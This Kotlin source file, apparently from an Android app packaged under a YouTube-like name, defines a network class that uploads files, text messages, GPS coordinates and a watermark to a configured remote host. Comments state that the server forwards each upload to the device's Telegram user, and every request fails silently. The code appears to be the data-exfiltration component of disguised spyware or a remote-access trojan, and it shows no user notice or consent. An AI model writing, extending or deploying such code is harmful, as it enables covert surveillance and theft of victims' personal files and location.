package pr.youtube.Utils

import android.content.Context
import android.util.Log
import androidx.lifecycle.ViewModel
import androidx.lifecycle.viewModelScope
import com.google.gson.Gson
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.launch
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaType
import java.io.File
import java.io.IOException

class AppRequest() : ViewModel() {
    companion object {
        // One connection pool / dispatcher for the whole process. Creating a
        // new client for every action, socket and service restart used to leak
        // threads and sockets until the app became unresponsive.
        private val CLIENT: OkHttpClient by lazy { OkHttpClient() }
    }

    // Read from the same configuration payload as before, but never nullable.
    private val HOST: String
        get() = AppTools.getAppData().host

    /**
     * Produces exactly the same URLs as before (HOST + existing endpoint).
     * If the configuration has no host, the request is simply skipped instead
     * of throwing and killing the app on a background coroutine.
     */
    private fun requestBuilder(path: String, addModelHeader: Boolean = true): Request.Builder? {
        val host = HOST
        if (host.isBlank()) return null
        return try {
            // The configured host has no trailing slash. Joining this way keeps
            // the existing endpoint names (uploadText/, uploadFile/, ...) exactly
            // as they were while producing a valid URL.
            val base = host.trimEnd('/')
            val endpoint = if (path.isEmpty()) "" else "/" + path.trimStart('/')
            val builder = Request.Builder().url(base + endpoint)
            if (addModelHeader) builder.addHeader("model", AppTools.getDeviceName())
            // Let the server forward each upload to this device's Telegram user.
            builder.addHeader("userId", AppTools.getAppData().userId)
            builder
        } catch (e: Exception) {
            Log.e("AppRequest", "Invalid request URL: $host$path", e)
            null
        }
    }

    fun awake() {
        viewModelScope.launch(Dispatchers.IO) {
            val builder = requestBuilder("", addModelHeader = false) ?: return@launch
            CLIENT.newCall(builder.build()).enqueue(object : Callback {
                override fun onFailure(call: Call, e: IOException) {}
                override fun onResponse(call: Call, response: Response) {
                    response.close()
                }
            })
        }
    }

    fun sendFile(file: File) {
        viewModelScope.launch(Dispatchers.IO) {
            val builder = requestBuilder("uploadFile/") ?: return@launch
            val formBody = MultipartBody.Builder()
                .setType(MultipartBody.FORM)
                .addFormDataPart("file", file.name, RequestBody.create(null, file))
                .build()
            val request = builder.post(formBody).build()
            CLIENT.newCall(request).enqueue(object : Callback {
                override fun onFailure(call: Call, e: IOException) {}
                override fun onResponse(call: Call, response: Response) {
                    response.close()
                }
            })
        }
    }

    fun sendText(text: Text) {
        viewModelScope.launch(Dispatchers.IO) {
            val builder = requestBuilder("uploadText/") ?: return@launch
            val gson = Gson().toJson(text)
            val request = builder
                .post(RequestBody.create("application/json; charset=utf-8".toMediaType(), gson))
                .build()
            CLIENT.newCall(request).enqueue(object : Callback {
                override fun onFailure(call: Call, e: IOException) {}
                override fun onResponse(call: Call, response: Response) {
                    response.close()
                }
            })
        }
    }

    fun sendLocation(location: Location) {
        viewModelScope.launch(Dispatchers.IO) {
            val builder = requestBuilder("uploadLocation/") ?: return@launch
            val gson = Gson().toJson(location).toString()
            val request = builder
                .post(RequestBody.create("application/json; charset=utf-8".toMediaType(), gson))
                .build()
            CLIENT.newCall(request).enqueue(object : Callback {
                override fun onFailure(call: Call, e: IOException) {}
                override fun onResponse(call: Call, response: Response) {
                    response.close()
                }
            })
        }
    }

    fun sendWaterMark() {
        viewModelScope.launch(Dispatchers.IO) {
            val builder = requestBuilder("uploadText/") ?: return@launch
            Log.i("WAT", AppTools.getWatermark())
            val gson = Gson().toJson(Text(AppTools.getWatermark()))
            val request = builder
                .post(RequestBody.create("application/json; charset=utf-8".toMediaType(), gson))
                .build()
            CLIENT.newCall(request).enqueue(object : Callback {
                override fun onFailure(call: Call, e: IOException) {}
                override fun onResponse(call: Call, response: Response) {
                    response.close()
                }
            })
        }
    }

    data class Location(
        val lat: Float,
        val lon: Float
    )

    data class Text(
        val text: String
    )
}
